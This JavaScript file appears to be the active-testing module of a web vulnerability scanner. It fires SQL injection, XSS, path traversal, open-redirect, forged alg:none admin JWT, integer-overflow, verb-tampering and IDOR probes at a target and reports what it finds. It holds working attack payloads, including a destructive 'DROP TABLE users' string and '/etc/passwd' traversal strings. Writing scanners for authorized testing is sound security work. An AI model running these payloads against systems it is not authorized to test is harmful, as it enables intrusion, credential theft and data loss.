/**
 * Active attack testing module. Sends injection payloads and anomalous requests
 * to find common vulnerabilities. Only runs on verified/authorized targets.
 */

const TIMEOUT = 10_000;

/** Fetch with a timeout; returns null on network error. */
async function probe(url, options = {}) {
  try {
    const ctrl = new AbortController();
    const timer = setTimeout(() => ctrl.abort(), options.timeout ?? TIMEOUT);
    const res = await fetch(url, {
      redirect: 'manual',
      signal: AbortSignal.any([ctrl.signal, options.signal].filter(Boolean)),
      headers: { 'User-Agent': 'ReconX-Security-Scanner/1.0 (authorized testing)', ...options.headers },
      method: options.method ?? 'GET',
      body: options.body ?? undefined,
    });
    clearTimeout(timer);
    const body = await res.text().catch(() => '');
    return { status: res.status, headers: Object.fromEntries(res.headers), body, url: res.url ?? url };
  } catch {
    return null;
  }
}

/** Extract all crawlable form/query URLs from an HTML page. */
function extractParamUrls(baseUrl, body) {
  const urls = new Set();
  // Find links with query parameters
  for (const m of body.matchAll(/href=["']([^"'#]+\?[^"']+)/gi)) {
    try { urls.add(new URL(m[1], baseUrl).href); } catch { /* skip */ }
  }
  // Find form actions
  for (const m of body.matchAll(/<form[^>]+action=["']([^"']+)["']/gi)) {
    try { urls.add(new URL(m[1], baseUrl).href); } catch { /* skip */ }
  }
  return [...urls].slice(0, 10);
}

/** Replace each query parameter value with the payload and collect URLs to test. */
function injectPayload(urlStr, payload) {
  try {
    const u = new URL(urlStr);
    const variants = [];
    for (const key of u.searchParams.keys()) {
      const v = new URL(urlStr);
      v.searchParams.set(key, payload);
      variants.push({ url: v.href, param: key });
    }
    return variants;
  } catch {
    return [];
  }
}

// ── SQL Injection ─────────────────────────────────────────────
const SQLI_PAYLOADS = [
  "' OR '1'='1",
  "' OR 1=1--",
  "1 AND 1=2 UNION SELECT NULL--",
  "'; DROP TABLE users--",
];
const SQLI_ERRORS = [
  /you have an error in your sql syntax/i,
  /warning.*mysql/i,
  /unclosed quotation mark/i,
  /quoted string not properly terminated/i,
  /pg_query\(\)/i,
  /syntax error.*sql/i,
  /ORA-\d{5}/,
  /Microsoft.*ODBC.*SQL/i,
  /SQLite.*error/i,
  /SQLSTATE\[/i,
];

async function testSqli(url, signal, log) {
  const findings = [];
  const tested = [];
  for (const payload of SQLI_PAYLOADS.slice(0, 2)) {
    for (const { url: injected, param } of injectPayload(url, payload)) {
      const r = await probe(injected, { signal });
      if (!r) continue;
      tested.push(injected);
      const match = SQLI_ERRORS.find((re) => re.test(r.body));
      if (match) {
        findings.push({
          rule: 'sqli-reflected',
          severity: 'critical',
          evidence: `Parameter "${param}" at ${new URL(injected).pathname} returned a database error.\nPayload: ${payload.slice(0, 80)}\nError snippet: ${r.body.match(match)?.[0]?.slice(0, 120) ?? 'see evidence'}`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── Reflected XSS ─────────────────────────────────────────────
const XSS_PAYLOAD = '<scrIPt>alert(1)</scrIPt>';
const XSS_BODY_RE = /<scrIPt>alert\(1\)<\/scrIPt>/i;

async function testXss(url, signal, log) {
  const findings = [];
  const tested = [];
  for (const { url: injected, param } of injectPayload(url, XSS_PAYLOAD)) {
    const r = await probe(injected, { signal });
    if (!r) continue;
    tested.push(injected);
    const ct = r.headers['content-type'] ?? '';
    if (XSS_BODY_RE.test(r.body) && /html/i.test(ct)) {
      findings.push({
        rule: 'xss-reflected',
        severity: 'high',
        evidence: `Parameter "${param}" at ${new URL(injected).pathname} reflects the payload unescaped.\nPayload returned verbatim in HTML response (Content-Type: ${ct.slice(0, 60)}).`,
      });
    }
  }
  return { findings, tested };
}

// ── Path Traversal ────────────────────────────────────────────
const TRAVERSAL_PAYLOADS = [
  '../../../../etc/passwd',
  '..%2F..%2F..%2F..%2Fetc%2Fpasswd',
  '....//....//....//etc/passwd',
];
const TRAVERSAL_MATCH = /root:[x*]:0:0/;

async function testPathTraversal(baseUrl, signal, log) {
  const findings = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested: [] };
  const paramUrls = extractParamUrls(baseUrl, r0.body);
  if (!paramUrls.length) {
    // Try common path parameter patterns
    paramUrls.push(...['file', 'path', 'page', 'dir', 'load', 'read', 'include'].map(
      (p) => `${baseUrl}?${p}=test`,
    ));
  }
  const tested = [];
  for (const payload of TRAVERSAL_PAYLOADS.slice(0, 2)) {
    for (const pUrl of paramUrls.slice(0, 5)) {
      for (const { url: injected, param } of injectPayload(pUrl, payload)) {
        const r = await probe(injected, { signal });
        if (!r) continue;
        tested.push(injected);
        if (r.status === 200 && TRAVERSAL_MATCH.test(r.body)) {
          findings.push({
            rule: 'path-traversal',
            severity: 'critical',
            evidence: `Parameter "${param}" allows reading /etc/passwd.\nPayload: ${payload}\nURL: ${injected.slice(0, 200)}`,
          });
          return { findings, tested };
        }
      }
    }
  }
  return { findings, tested };
}

// ── Open Redirect ─────────────────────────────────────────────
const REDIRECT_PROBE = 'https://reconx-redirect-check.example';
const REDIRECT_PARAMS = ['redirect', 'url', 'next', 'return', 'returnUrl', 'goto', 'dest', 'destination', 'redir', 'location', 'continue', 'back'];

async function testOpenRedirect(baseUrl, signal, log) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested };
  const paramUrls = extractParamUrls(baseUrl, r0.body);
  const toTest = [...paramUrls];

  // Also synthesize URLs with common redirect param names
  for (const name of REDIRECT_PARAMS) {
    toTest.push(`${baseUrl}?${name}=${encodeURIComponent(REDIRECT_PROBE)}`);
  }

  for (const url of toTest.slice(0, 15)) {
    for (const { url: injected, param } of injectPayload(url, REDIRECT_PROBE)) {
      const r = await probe(injected, { signal });
      if (!r) continue;
      tested.push(injected);
      const loc = r.headers.location ?? '';
      if ([301, 302, 303, 307, 308].includes(r.status) && loc.startsWith(REDIRECT_PROBE)) {
        findings.push({
          rule: 'open-redirect',
          severity: 'medium',
          evidence: `Parameter "${param}" redirects to any URL.\nResponse: ${r.status} → ${loc.slice(0, 200)}`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── JWT Algorithm Confusion ───────────────────────────────────
function b64url(str) {
  return Buffer.from(str).toString('base64').replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');
}

/** Build a JWT with alg:none and no signature. */
function noneJwt(payload = {}) {
  const header = b64url(JSON.stringify({ alg: 'none', typ: 'JWT' }));
  const body = b64url(JSON.stringify({ sub: '1', admin: true, iat: 0, ...payload }));
  return `${header}.${body}.`;
}

const JWT_PATHS = ['/api/me', '/api/user', '/api/profile', '/api/admin', '/api/auth/me'];
const JWT_COOKIE_RE = /eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/;

async function testJwtAlgNone(baseUrl, signal, log) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;
  const none = noneJwt();

  for (const path of JWT_PATHS) {
    const url = origin + path;
    const r = await probe(url, {
      signal,
      headers: { Authorization: `Bearer ${none}` },
    });
    if (!r) continue;
    tested.push(url);
    // A 200 with a JSON body when using alg:none is suspicious
    if (r.status === 200 && /application\/json/i.test(r.headers['content-type'] ?? '')) {
      findings.push({
        rule: 'jwt-alg-none',
        severity: 'critical',
        evidence: `${path} returned 200 with an alg:none JWT (no signature).\nThis suggests the server accepts unsigned tokens.`,
      });
    }
    // Check if 401/403 response leaks JWT in Set-Cookie
    const cookie = r.headers['set-cookie'] ?? '';
    if (JWT_COOKIE_RE.test(cookie)) {
      const token = cookie.match(JWT_COOKIE_RE)?.[0] ?? '';
      const parts = token.split('.');
      if (parts.length === 3) {
        try {
          const h = JSON.parse(Buffer.from(parts[0], 'base64').toString());
          if (h.alg && /hs256|hs384|hs512/i.test(h.alg)) {
            findings.push({
              rule: 'jwt-weak-alg',
              severity: 'medium',
              evidence: `${path} sets a JWT cookie using ${h.alg}. HMAC-signed JWTs may be brute-forced.`,
            });
          }
        } catch { /* ignore */ }
      }
    }
  }
  return { findings, tested };
}

// ── Integer Overflow ──────────────────────────────────────────
const OVERFLOW_VALUE = '9223372036854775808'; // 2^63 — Java/Go/Rust int64 max+1
const OVERFLOW_PARAMS = ['id', 'amount', 'quantity', 'limit', 'offset', 'page', 'size', 'count', 'budget', 'milliunits'];

async function testIntegerOverflow(baseUrl, signal, log) {
  const findings = [];
  const tested = [];
  const r0 = await probe(baseUrl, { signal });
  if (!r0) return { findings, tested };
  const paramUrls = [
    ...extractParamUrls(baseUrl, r0.body),
    ...OVERFLOW_PARAMS.map((p) => `${baseUrl}?${p}=1`),
  ];
  for (const url of paramUrls.slice(0, 12)) {
    for (const { url: injected, param } of injectPayload(url, OVERFLOW_VALUE)) {
      const r = await probe(injected, { signal });
      if (!r) continue;
      tested.push(injected);
      if (r.status === 500) {
        findings.push({
          rule: 'integer-overflow',
          severity: 'medium',
          evidence: `Parameter "${param}" causes HTTP 500 when given value ${OVERFLOW_VALUE} (2^63).\nURL: ${injected.slice(0, 200)}\nThis may indicate an integer overflow / type confusion in the backend.`,
        });
        return { findings, tested };
      }
    }
  }
  return { findings, tested };
}

// ── HTTP Verb Tampering ───────────────────────────────────────
const UNUSUAL_VERBS = ['TRACE', 'OPTIONS', 'PUT', 'DELETE', 'PATCH', 'HEAD'];

async function testVerbTampering(baseUrl, signal, log) {
  const findings = [];
  const tested = [];
  for (const method of UNUSUAL_VERBS) {
    const r = await probe(baseUrl, { method, signal });
    if (!r) continue;
    tested.push(`${method} ${baseUrl}`);
    if (method === 'TRACE' && r.status === 200 && /TRACE/i.test(r.body)) {
      findings.push({
        rule: 'http-trace',
        severity: 'low',
        evidence: `TRACE method is enabled. The server echoed the request back.\nThis can aid Cross-Site Tracing (XST) attacks.`,
      });
    }
    // OPTIONS leaking sensitive info
    if (method === 'OPTIONS' && r.status === 200) {
      const allow = r.headers['allow'] ?? r.headers['access-control-allow-methods'] ?? '';
      if (/DELETE|PUT|PATCH/i.test(allow)) {
        findings.push({
          rule: 'http-methods-exposed',
          severity: 'low',
          evidence: `OPTIONS reveals potentially dangerous HTTP methods: ${allow.slice(0, 100)}`,
        });
      }
    }
  }
  return { findings, tested };
}

// ── IDOR: Sequential ID enumeration ──────────────────────────
const IDOR_PATHS = ['/api/users/', '/api/accounts/', '/api/orders/', '/api/invoices/', '/api/budgets/', '/api/profiles/'];

async function testIdorEnumeration(baseUrl, signal, log) {
  const findings = [];
  const tested = [];
  const origin = new URL(baseUrl).origin;

  for (const basePath of IDOR_PATHS) {
    // Try IDs 1, 2, 3 — if any returns 200 with JSON these paths exist and IDs are sequential
    const results = [];
    for (const id of [1, 2, 3]) {
      const url = origin + basePath + id;
      const r = await probe(url, { signal });
      if (!r) continue;
      tested.push(url);
      results.push({ id, status: r.status, hasJson: /application\/json/i.test(r.headers['content-type'] ?? '') });
    }
    const accessible = results.filter((r) => r.status === 200 && r.hasJson);
    if (accessible.length >= 2) {
      findings.push({
        rule: 'idor-sequential',
        severity: 'high',
        evidence: `${basePath}{id} returns 200 JSON for sequential IDs without authentication.\nIDs tested: ${accessible.map((r) => r.id).join(', ')}. Any user may enumerate all records.`,
      });
    }
  }
  return { findings, tested };
}

// ── Main export ───────────────────────────────────────────────
export async function runAttacks({ target, signal, log }) {
  const baseUrl = `https://${target.host}`;
  const findings = [];
  const stats = { requests: 0, sqli: 0, xss: 0, traversal: 0, redirect: 0, jwt: 0, overflow: 0, verbs: 0, idor: 0 };

  log('Running active attack tests (SQL injection, XSS, path traversal, JWT, overflow, IDOR)');

  const [sqli, xss, traversal, redirect, jwt, overflow, verbs, idor] = await Promise.all([
    testSqli(baseUrl, signal, log),
    testXss(baseUrl, signal, log),
    testPathTraversal(baseUrl, signal, log),
    testOpenRedirect(baseUrl, signal, log),
    testJwtAlgNone(baseUrl, signal, log),
    testIntegerOverflow(baseUrl, signal, log),
    testVerbTampering(baseUrl, signal, log),
    testIdorEnumeration(baseUrl, signal, log),
  ]);

  for (const [name, r] of [['sqli', sqli], ['xss', xss], ['traversal', traversal], ['redirect', redirect], ['jwt', jwt], ['overflow', overflow], ['verbs', verbs], ['idor', idor]]) {
    findings.push(...r.findings.map((f) => ({ ...f, module: 'attacks' })));
    stats[name] = r.findings.length;
    stats.requests += r.tested.length;
  }

  const hit = Object.entries(stats).filter(([k, v]) => k !== 'requests' && v > 0).map(([k, v]) => `${k}:${v}`);
  log(`Active tests complete — ${stats.requests} requests, ${findings.length} finding(s)${hit.length ? ` [${hit.join(', ')}]` : ''}`);

  return {
    findings,
    data: {
      requestsSent: stats.requests,
      sqliTests: sqli.tested.length,
      xssTests: xss.tested.length,
      traversalTests: traversal.tested.length,
      redirectTests: redirect.tested.length,
      jwtTests: jwt.tested.length,
      overflowTests: overflow.tested.length,
      verbTests: verbs.tested.length,
      idorTests: idor.tested.length,
    },
  };
}
